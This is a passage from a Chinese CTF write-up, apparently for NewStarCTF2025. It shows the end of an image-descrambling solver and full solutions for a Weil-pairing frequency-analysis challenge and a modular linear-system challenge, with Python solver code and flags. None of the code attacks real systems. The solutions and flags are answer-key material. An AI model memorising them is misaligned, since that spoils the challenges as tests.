27    scrambled = []
28    for x in range(w):
29        for y in range(h):
30            scrambled.append(pixels[x, y])
31
32    # 逆置换：original[j] = scrambled[k] 当 P[k] == j
33    original = [None] * n
34    for k, j in enumerate(P):
35        original[j] = scrambled[k]
36
37    # 写回原始顺序的像素到图像
38    index = 0
39    for x in range(w):
40        for y in range(h):
41            pixels[x, y] = original[index]
42            index += 1
43
44    img.save(output_path)
45    return output_path
46
47
48if __name__ == "__main__":
49    out = recover()
```

得到图片：

![NewStarCTF2025-21](./images/22.webp)

用 StegSolve 处理一下：

![NewStarCTF2025-22](./images/23.webp)

#### FLAG

flag

```
🚩flag{Does_it_look_chaotic?This_just_the_beginning!}
```

### [Cry]weil的噪声与秩序

#### Challenge

> Weil配对是一种强大的工具，能将椭圆曲线上的点映射到乘法群中，创造出结构化的“秩序”。但当随机噪声被引入其中，这种秩序便会被打破。
> 你的任务是分析一组被Weil配对加密的数据，其中一部分是纯粹的秩序，另一部分则被强烈的噪声污染。区分它们，你就能读懂隐藏在背后的信息

#### Solution

**加密逻辑复原：**

根据 `task.sage` 的核心片段：

- 构造有限域 `GF(p)` 和椭圆曲线 `E: y^2 = x^3 + 4`；令群阶含有因子 `2^2*3^2*...`。
- 将明文 `flag` 转为 8 位二进制序列；逐位处理：
  - 若位为 `1`：
    - 取 `(o//2//2)*E.random_element()` 生成 2-幂张量上的点 `P,Q`；
    - 计算 `d = P.weil_pairing(Q, 2) * getrandbits(381)`；
    - 将 `d` 记入密文列表 `c`。
  - 若位为 `0`：
    - 取 `(o//3//3)*E.random_element()` 生成 3-幂张量上的点 `P,Q`；
    - 计算 `d = P.weil_pairing(Q, 3)`（无噪声）；
    - 将 `d` 记入密文列表 `c`。
- 最终将 `c` 写入 `c.py`。

关键性质：

- Weil 配对 `e_r(P,Q)` 的值属于单位根集合 `μ_r`，其大小为 `r`。
  - `r=2` 时，`μ_2 = {+1, -1}`；但此分支随后乘以一个随机 381 位整数，结果几乎从不重复。
  - `r=3` 时，`μ_3` 仅有 3 个可能值，且不乘噪声，因而在密文中会大量重复出现。
- 因此，密文数组中“重复频率最高的三个值”几乎必然来自 `μ_3`，对应位 `0`；其余基本为一次性随机值，对应位 `1`。

**解题思路：**

1. 读取 `c.py` 中的密文数组（Python 可直接 `import c`）。
2. 统计出现频率，取 Top-3 的值集合作为 `μ_3` 候选（判定为位 `0`）。
3. 其余值判定为位 `1`。
4. 每 8 位拼成一个字节，并按 UTF-8 解码为字符串得到 `flag`。

该思路完全依赖频率分布，不需要域参数 `p`、曲线细节或进行任何椭圆曲线/配对运算。

python

```python
1from collections import Counter
2
3try:
4    import c as c_module
5    arr = getattr(c_module, 'c', c_module)
6except Exception as e:
7    raise SystemExit(f"无法加载密文列表：{e}")
8
9# 选择出现频率最高的三个数，作为 μ_3 的候选集合
10cnt = Counter(arr)
11roots_three = set(v for v, _ in cnt.most_common(3))
12
13bits = ['0' if x in roots_three else '1' for x in arr]
14
15# 按 8 位组装为字节
16flag_bytes = [int(''.join(bits[i:i+8]), 2) for i in range(0, len(bits), 8)]
17flag = bytes(flag_bytes)
18
19print("Decoded flag bytes:", flag)
20try:
21    print("Decoded flag string:", flag.decode('utf-8'))
22except UnicodeDecodeError:
23    # 回退显示可见字符
24    print("Decoded flag (latin1):", flag.decode('latin1'))
```

#### FLAG

flag

```
🚩flag{let_m3_exam1n3_wh3ther_U_h@v3_handled_weil_pair1n9}
```

### [Cry]随机数之旅3.6

#### Challenge

> 关键在你拥有的信息

#### Solution

**加密逻辑复原：**

根据 `random_jerni3.py` 的核心片段：

- 生成随机 `flag = 'flag{' + uuid4 + '}'`，令总长度为 `n`。
- 取大素数 `p = random_prime(2**64)`，在有限域 `Zmod(p)` 上工作。
- 设 `m = n - 6`，构造随机矩阵 `A ∈ Zmod(p)^{m×n}`（元素取自 `[p//2, p-1]`）。
- 将 `x = [ord(c) for c in flag]` 视为长度为 `n` 的向量，计算 `b = A * x (mod p)`。
- 输出到 `output.txt`：第 1 行 `p`，第 2 行 `A`（按“行列表”序列化），第 3 行 `b`。

关键性质：

- 已知的 6 个字符位置与值：`'f','l','a','g','{'` 与 `'}'`。
- 未知字符个数为 `n-6 = m`，因此由未知列形成的子矩阵 `A_unknown` 为一个 `m×m` 方阵。
- 在素域 `Zmod(p)` 上，随机方阵满秩概率极高；故线性系统可用“模 `p` 的高斯消元”直接求解。

**解题思路：**

1. 读取 `output.txt` 的三行，解析得到 `p`、矩阵行列表 `A_rows`、向量 `b`。
2. 先从 `b` 中扣除已知 6 列的贡献，得到 `b' = b - A_known * x_known (mod p)`。
3. 抽取未知列形成方阵 `A_unknown`，在 `Zmod(p)` 上对方程组 `A_unknown * x_unknown ≡ b'` 做高斯消元，解出未知的 36 个 ASCII 值。
4. 与已知 6 个字符合并，得到完整向量 `x`，转为字符串即为 `flag`。
5. 校验 `flag` 格式：应为 `flag{<36位UUID>}`，检查连字符位置、版本位为 `4`、变体位为 `8/9/a/b`，并用 `uuid` 标准库验证。

python

```python
1import ast
2import uuid
3
4def modinv(a: int, p: int) -> int:
5    a %= p
6    if a == 0:
7        raise ValueError("No modular inverse")
8    t, new_t = 0, 1
9    r, new_r = p, a
10    while new_r != 0:
11        q = r // new_r
12        t, new_t = new_t, t - q * new_t
13        r, new_r = new_r, r - q * new_r
14    if r != 1:
15        raise ValueError("Element not invertible modulo p")
16    return t % p
17
18def solve_mod_square(A, b, p):
19    n = len(A)
20    M = [row[:] + [b[i] % p] for i, row in enumerate(A)]
21    for col in range(n):
22        pivot = None
23        for r in range(col, n):
24            if M[r][col] % p != 0:
25                pivot = r
26                break
27        if pivot is None:
28            raise ValueError(f"Matrix is singular at column {col}")
29        if pivot != col:
30            M[col], M[pivot] = M[pivot], M[col]
31        inv = modinv(M[col][col], p)
32        for j in range(col, n + 1):
33            M[col][j] = (M[col][j] * inv) % p
34        for r in range(n):
35            if r == col:
36                continue
37            factor = M[r][col] % p
38            if factor:
39                for j in range(col, n + 1):
40                    M[r][j] = (M[r][j] - factor * M[col][j]) % p
41    return [M[i][n] % p for i in range(n)]
42
43def main():
44    with open("output.txt", "r") as f:
45        lines = [line.strip() for line in f]
46    p = int(lines[0])
47    A_rows = ast.literal_eval(lines[1])
48    b = list(ast.literal_eval(lines[2]))
49    m = len(A_rows)
50    n = len(A_rows[0])
51    known_indices = [0, 1, 2, 3, 4, n - 1]
52    known_values = {0: ord('f'), 1: ord('l'), 2: ord('a'), 3: ord('g'), 4: ord('{'), n - 1: ord('}')}
53    b_prime = [0] * m
54    for i in range(m):
55        s = 0
56        for k in known_indices:
57            s = (s + A_rows[i][k] * known_values[k]) % p
58        b_prime[i] = (b[i] - s) % p
59    unknown_indices = [j for j in range(n) if j not in known_indices]
60    A_unknown = [[A_rows[i][j] % p for j in unknown_indices] for i in range(m)]
61    x_unknown = solve_mod_square(A_unknown, b_prime, p)
62    x_full = [0] * n
63    for k, v in known_values.items():
64        x_full[k] = v
65    for idx_pos, j in enumerate(unknown_indices):
66        x_full[j] = x_unknown[idx_pos]
67    flag = ''.join(chr(v) for v in x_full)
68    print(flag)
69
70if __name__ == "__main__":
71    main()
```

#### FLAG

flag

```
🚩flag{0b319110-bdfa-411c-957f-50bdabe1fa1c}
```

## Footnotes

1. AI忘记翻译了（笑） [↩](#user-content-fnref-1)
